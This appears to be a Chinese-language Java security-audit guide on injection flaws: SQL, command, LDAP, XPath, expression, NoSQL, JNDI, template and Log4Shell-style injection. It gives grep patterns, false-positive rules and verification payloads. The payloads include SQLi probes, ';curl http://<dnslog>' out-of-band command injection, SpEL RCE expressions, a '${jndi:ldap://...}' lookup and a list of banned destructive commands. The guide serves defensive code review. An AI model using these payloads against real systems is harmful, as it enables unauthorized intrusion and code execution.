# 第一类：注入类漏洞审计

注入漏洞的本质：**用户可控数据进入解释器（SQL/Shell/LDAP/XPath/表达式引擎）的代码上下文，而非数据上下文**。审计核心是追踪 source → sink，并确认中间没有有效的参数化/转义/白名单。

---

## 1.1 SQL 注入

### Sink 清单（危险汇聚点）

| 场景 | 危险写法 | 安全写法 |
|------|----------|----------|
| JDBC | `Statement.execute(sql)`、`createStatement()` + 字符串拼接 | `PreparedStatement` + `?` 占位符 |
| JDBC | `stmt.executeQuery("...'" + x + "'...")` | `ps.setString(1, x)` |
| MyBatis XML | `${param}`（直接文本替换，**不转义**） | `#{param}`（预编译占位符） |
| MyBatis 注解 | `@Select("... ${arg} ...")` | `@Select("... #{arg} ...")` |
| JPA/Hibernate | `createQuery("... " + x)`、`createNativeQuery` 拼接 | 命名参数 `:x` + `setParameter` |
| Spring JdbcTemplate | `queryForList("select ... " + x)` | `query(sql, args, rowMapper)` 参数化 |

### 重点：MyBatis `${}` vs `#{}`

- `#{}`：MyBatis 生成 `?` 预编译占位符，**安全**。
- `${}`：直接字符串拼接进 SQL，**默认危险**。
- 但 `${}` 并非全是漏洞——以下是常见**合法**用途（误报排除）：
  - `ORDER BY ${orderBy}`、`${columnName}`：列名/排序方向无法用 `#{}`，需用 `${}`。这类要看值是否来自**白名单**，而非直接用户输入。
  - `${}` 值来源若是后端常量/枚举映射，则不可控。

**审计动作**：
```
1. Grep '\$\{' 在 **/*.xml 和 mapper 注解中，列出所有 ${} 用法。
2. 对每处，回溯该参数 → Mapper 接口方法 → Service → Controller，
   判断该参数是否来自 HTTP 入口且无白名单约束。
3. 特别关注：order by / sort / 表名 / in (${ids}) / like '%${kw}%'。
```

正则起点：
- `grep -nE '\$\{[^}]+\}'`（XML/注解里的 ${}）
- `grep -nE '(createStatement|executeQuery|executeUpdate|execute)\s*\(' `
- `grep -nE 'createQuery|createNativeQuery|createSQLQuery'`
- 字符串拼接 SQL：`grep -nE '"(SELECT|INSERT|UPDATE|DELETE|select|insert|update|delete)[^"]*"\s*\+'`

### 误报排除
- 参数已走 `#{}` / `PreparedStatement.set*` → 安全。
- `${}` 的值在进入前经过严格白名单校验（如 `if(!Arrays.asList("asc","desc").contains(order)) throw`）→ 已缓解。
- ORM 自动参数化的派生查询（Spring Data `findByXxx`）→ 安全。

### 验证要点（详见 08）
- 布尔盲注：`?id=1 AND 1=1` vs `?id=1 AND 1=2` 响应差异。
- 时间盲注（MySQL）：`?id=1 AND SLEEP(5)`，对比响应耗时。
- 报错/联合**只读读数**：`extractvalue(1,concat(0x7e,database(),0x7e,user()))` 或 `UNION SELECT database(),user(),version()`（列数与类型需匹配），用库名、当前数据库用户、版本号证明危害即可。
- 报错注入（版本）：`extractvalue(1,concat(0x7e,version()))`。
- `like '%${kw}%'` 处可用 `%' AND '1'='1` 闭合测试。
- **禁止**验证 PoC 中使用 `UPDATE`/`DELETE`/`DROP`/`INSERT` 或拖取业务表明文大批量数据。

---

## 1.2 命令注入

### Sink 清单
| API | 说明 |
|-----|------|
| `Runtime.getRuntime().exec(cmd)` | `exec(String)` 会按空格拆分；`exec(String[])` 较安全但仍可注入参数 |
| `new ProcessBuilder(cmd...)` | 同上 |
| `Runtime.exec(new String[]{"sh","-c", userInput})` | **高危**：`sh -c` 把整串交给 shell 解释 |
| Apache Commons Exec `CommandLine.parse(str)` | 拼接用户输入时危险 |
| Groovy `"cmd".execute()` | 危险 |

### 审计动作
```
grep -nE 'Runtime\.getRuntime\(\)\.exec|getRuntime\(\)\.exec|new\s+ProcessBuilder|CommandLine\.parse|\.execute\(\)'
```
对每处：
1. 看参数是否含用户输入拼接。
2. 重点看 `sh -c` / `cmd /c` / `bash -c` 模式——即便用数组传参，最后一个元素拼接了用户输入仍可注入（`;`、`|`、`&&`、`$()`、反引号、换行）。
3. 即使用 `exec(String[])`，若把用户输入作为某个参数，仍可能造成**参数注入**（如 `tar`、`ffmpeg`、`git` 的危险参数）。

### 误报排除
- 命令与参数完全为硬编码常量，无用户输入 → 安全。
- 用户输入经过严格白名单（只允许 `[a-zA-Z0-9_]`）→ 缓解。
- 注意：仅做 `replace(";","")` 之类黑名单**不可靠**（可用 `|`、`\n`、`$()` 绕过）。

### 验证（无损）
- 回显型：注入 `;id` / `&&whoami` / `| ipconfig`，看回显。
- 无回显：DNSLog/HTTP 外带 `;curl http://<dnslog>` 或 `;ping <dnslog>`。
- 时间型：`;sleep 5` / `&& timeout 5`。
- **严禁**破坏性命令（`rm`、`shutdown`、`mkfs`、`:(){:|:&};:`）。

---

## 1.3 LDAP 注入

### Sink
- `DirContext.search(base, filter, ...)`，`filter` 由用户输入拼接。
- `InitialDirContext` / `LdapContext` 查询过滤器拼接。
- Spring LDAP `LdapTemplate.search()` 拼接 filter。

### 审计动作
```
grep -nE 'DirContext|InitialDirContext|LdapContext|LdapTemplate|search\(|new\s+SearchControls'
```
看 LDAP filter（形如 `(uid=`+user+`)`）是否拼接用户输入。攻击者可注入 `*` / `)(uid=*)` / `*)(|(objectClass=*)` 实现认证绕过或信息枚举。

### 安全写法
- 使用 `javax.naming.directory` 的转义，或 Spring LDAP `LdapQueryBuilder` / `Filter` 对象（`EqualsFilter` 等会自动转义）。
- 对 filter 特殊字符 `* ( ) \ NUL` 做 RFC4515 转义。

### 验证
- 在用户名处填 `*`，观察是否返回多个/全部条目。
- `admin)(&)` 之类闭合测试认证绕过。

---

## 1.4 XPath 注入

### Sink
- `XPath.evaluate(expr, ...)` / `XPath.compile(expr)`，`expr` 拼接用户输入。
- `XPathExpression`、`javax.xml.xpath` 系列。

### 审计动作
```
grep -nE 'XPath|XPathExpression|\.evaluate\(|\.compile\(|selectNodes|selectSingleNode'
```
查表达式如 `"/users/user[name/text()='" + name + "']"` 是否拼接用户输入。可注入 `' or '1'='1` 绕过。

### 安全写法
- 使用 XPath 变量绑定：`XPathVariableResolver` + `$var`，而非字符串拼接。

### 验证
- 在 name 处填 `' or '1'='1` 或 `'] | //* | a['`，看是否返回额外数据。

---

## 1.5 表达式注入（SpEL / OGNL / EL）

最危险的注入之一，常可直接 RCE。

### SpEL（Spring Expression Language）
Sink：
- `ExpressionParser.parseExpression(userInput).getValue()`
- `new SpelExpressionParser().parseExpression(...)`
- `@Value` 中拼接、`@PreAuthorize` 中拼接用户输入
- Spring Security 表达式、`StandardEvaluationContext`（比 `SimpleEvaluationContext` 危险）

审计：
```
grep -nE 'SpelExpressionParser|ExpressionParser|parseExpression|StandardEvaluationContext|getValue\('
```
RCE 典型 payload：
```
T(java.lang.Runtime).getRuntime().exec("calc")
new java.lang.ProcessBuilder("id").start()
```
缓解：用 `SimpleEvaluationContext`（禁用类型引用、构造器、bean 引用），或根本不让用户输入进入表达式。

### OGNL（Struts2 / 部分框架）
Sink：
- Struts2 标签、`%{...}`、`#` 上下文、`ActionContext`
- `Ognl.getValue(expr, ...)`
历史重灾区：Struts2 S2-001/005/013/016/045/057 等。多与 OGNL 表达式执行有关。
审计：定位 Struts2 版本（见 frameworks.md），检查 `struts.xml`、动态方法调用 `DMI`、`redirect:${param}`、文件上传 Content-Type（S2-045）。

### EL（JSP EL / JUEL）
Sink：
- JSP 中 `${param.xxx}` 进入 `eval`，或 `ExpressionFactory.createValueExpression` 拼接用户输入。
- 双重 EL 评估（如把用户输入回显进 JSP 再被 EL 解析）。

### 验证（表达式注入，无损）
- 先用算术探测：`${7*7}` / `%{7*7}` / `#{7*7}`，看是否返回 `49`（确认表达式被执行）。
- 确认后用 `T(java.lang.System).getProperty("user.name")` 等只读探测，**不要**直接执行破坏性命令；RCE 证明用 `id`/`whoami` 回显即可。

---

## 1.6 NoSQL / Redis / 搜索查询注入

### MongoDB / NoSQL
Sink：
- `BasicQuery`、`Criteria.where(...).is(...)` 旁路拼接 JSON 字符串。
- `Document.parse(userInput)`、`JSON.parse` 后直接作为查询条件。
- 接收任意 Map/JSONObject 作为查询条件，未限制操作符（`$ne`、`$gt`、`$where`、`$regex`）。

审计：
```
grep -nE 'MongoTemplate|BasicQuery|Document\.parse|Criteria\.where|findOne|find\(|aggregate\('
grep -nE '\$where|\$regex|\$ne|\$gt|\$or|\$and'
```

误报排除：
- 查询条件由服务端固定构造，用户仅作为普通值绑定。
- 请求 DTO 不允许传入 `$` 开头操作符或任意 Map 条件。

### Redis / 缓存命令注入
Sink：
- 用户控制 key 前缀、Lua 脚本、频道名、命令参数，进入 `RedisTemplate.execute`、`eval`、`executePipelined`。
- Lettuce/Jedis 低层命令拼接。

审计：
```
grep -nE 'RedisTemplate|StringRedisTemplate|Jedis|Lettuce|executePipelined|execute\(|eval\(|publish\('
```
重点看是否能删除/覆盖其他租户 key，或通过 Lua 执行高成本脚本造成阻塞。

### Elasticsearch / Lucene 查询注入
Sink：
- 用户输入进入 `queryStringQuery`、Lucene query syntax、Painless script、SQL-like search。
- 查询 DSL 直接由请求 JSON 透传。

审计：
```
grep -nE 'queryStringQuery|simpleQueryStringQuery|QueryBuilders|SearchSourceBuilder|scriptQuery|Painless|Elasticsearch|OpenSearch'
```
判定：用户可控查询语法可能绕过过滤、扩大查询范围或造成高成本查询 DoS。

---

## 1.7 JNDI / 模板 / 脚本执行注入

### JNDI 注入
Sink：
- `InitialContext.lookup(userInput)`、`JndiTemplate.lookup`、`JNDIObjectFactoryBean`。
- 用户控制 LDAP/RMI URL、数据源名称或配置中心变量。

审计：
```
grep -nE 'InitialContext|JndiTemplate|lookup\(|ldap://|rmi://|JNDI|NamingException'
```
风险：在受影响 JDK/组件/本地 gadget 条件下可 RCE；至少可能 SSRF 或加载恶意工厂。

### SSTI（模板注入）
Sink：
- FreeMarker `Template` / `process`、Velocity `evaluate` / `mergeTemplate`、Thymeleaf 动态模板名或内联表达式。
- 用户控制模板内容、模板路径、片段名、表达式。

审计：
```
grep -nE 'FreeMarker|Configuration|getTemplate|new Template|process\(|Velocity|evaluate\(|mergeTemplate|TemplateEngine|process\('
grep -nE 'th:utext|__\$\\{|\\[\\[\\$\\{|\\$\\{.*param|#set\('
```
误报排除：用户仅控制普通模型值，模板文件和表达式由服务端固定，且模板引擎默认转义。

### 脚本引擎注入
Sink：
- `ScriptEngine.eval(userInput)`、GroovyShell/Eval、MVEL、Aviator、QLExpress、JEXL。

审计：
```
grep -nE 'ScriptEngine|ScriptEngineManager|\.eval\(|GroovyShell|Eval\.|MVEL|AviatorEvaluator|ExpressRunner|JexlEngine'
```
修复：不要执行用户表达式；必须表达式化时使用沙箱、白名单函数、资源限制和超时。

---

## 1.8 日志注入 / 日志框架 JNDI（Log4Shell 式）

把**用户可控数据直接写进日志消息**，在受影响的日志框架上可触发 JNDI 远程加载 RCE（Log4Shell），即使无 RCE 也可能造成**日志伪造/CRLF 换行注入**污染日志、欺骗分析系统。注意：这条是**审计动作**，依赖版本与 CVE 比对见 `06-dependencies.md`——不要"查了依赖却没在代码里追这个 sink"。

### Sink（日志记录点）
- Log4j2：`logger.info/error/warn/debug(userInput)`、`{}` 占位符的参数同样会被插值（`${jndi:...}` 在消息文本与参数里都触发）。
- 受影响：**Log4j2 2.0–2.14.1**（Log4Shell, CVE-2021-44228/45046/45105）、Logback `<1.2.9`（CVE-2021-42550，需配置可控）、Log4j 1.x（EOL，JMSAppender/SocketServer 反序列化）。
- 常被忽略的可控源：`User-Agent`、`X-Forwarded-For`、`Referer`、用户名、搜索词、订单备注等**最终会被记日志**的字段。

### 审计动作
```
grep -nE '(log|logger|LOG|LOGGER)\.(trace|debug|info|warn|error|fatal)\s*\(' 
grep -nE '\$\{jndi:|\$\{env:|\$\{sys:|\$\{lower:|\$\{::-'      # 已落地的 payload 痕迹/测试残留
```
对每处：(1) 该日志参数是否含用户可控数据；(2) Log4j2 版本是否在受影响区间（交 06 核对）；(3) 是否配了缓解（`log4j2.formatMsgNoLookups=true`、移除 `JndiLookup.class`、升级 ≥2.17.1）；(4) 即便已升级修 RCE，仍要看是否有 **CRLF/换行**进入日志（见 `04` 的 CRLF/Header 注入）。

### 误报排除 / 判定
- 已升级到 ≥2.17.1 或已设 `formatMsgNoLookups` 并移除 `JndiLookup` → RCE 面缓解，但日志伪造面仍需看 CRLF。
- 记录的是服务端常量、已强类型化（`Long`/枚举）→ 不可控。

### 验证（无损）
- DNSLog 回连：在可控字段填 `${jndi:ldap://<token>.dnslog.cn/a}`，观察是否产生 DNS/LDAP 回连（**仅证明可达，不加载恶意 factory、不落地 RCE**）。
- 出网受限时用 `${jndi:dns://<token>.dnslog.cn}` 或观察异常/耗时差异。

---

## 本类输出要求
对每个发现，记录：source（哪个 HTTP 参数/消息字段/外部回调字段）→ 经过哪些方法 → sink（具体 API + `文件:行号`）→ 是否参数化/转义/白名单/沙箱 → 置信度。SQL 注入区分"字符串拼接 / `${}` / ORM 拼接"三种成因；表达式、模板、脚本、JNDI 类问题必须写清执行上下文与可达前提。
